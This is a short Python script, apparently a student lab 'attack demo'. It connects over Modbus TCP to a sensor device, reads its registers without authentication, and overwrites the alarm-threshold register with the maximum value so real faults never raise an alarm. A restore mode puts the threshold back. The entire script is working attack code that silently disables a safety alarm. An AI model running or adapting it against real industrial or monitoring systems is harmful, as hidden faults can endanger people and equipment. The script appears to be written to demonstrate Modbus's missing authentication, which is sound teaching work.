#!/usr/bin/env python3
"""Project 2 - ATTACK DEMO (own lab only).

Modbus TCP has no authentication, so any host on the network can overwrite a
device's settings. This raises the alarm threshold so a real fault never alarms.
Run with no argument to attack, or 'restore' to put it back.
"""
import sys
from pymodbus.client import ModbusTcpClient

PI_IP = "192.168.1.46"
REG_ALARM = 3
ATTACK_VALUE = 65535    # the biggest a register holds -> threshold ~6.55 g, never reached
NORMAL_VALUE = 1000     # the real threshold: 0.10 g x 10000


def main():
    restore = len(sys.argv) > 1 and sys.argv[1] == "restore"
    client = ModbusTcpClient(PI_IP, port=502)
    if not client.connect():
        print("Could not connect to", PI_IP)
        return

    rr = client.read_holding_registers(address=0, count=4)      # recon: read, no password
    print("Registers before:", rr.registers)
    print(f"  alarm threshold = {rr.registers[3] / 10000:.4f} g")

    value = NORMAL_VALUE if restore else ATTACK_VALUE
    client.write_register(address=REG_ALARM, value=value)       # the attack: write, no password
    print(f"\n[{'RESTORE' if restore else 'ATTACK'}] wrote {value} to register {REG_ALARM}")

    rr = client.read_holding_registers(address=0, count=4)      # confirm the change took
    print("Registers after: ", rr.registers)
    print(f"  alarm threshold = {rr.registers[3] / 10000:.4f} g")
    if not restore:
        print("\nAlarm disabled. Shake the sensor hard and watch the dashboard stay green.")
    client.close()


if __name__ == "__main__":
    main()
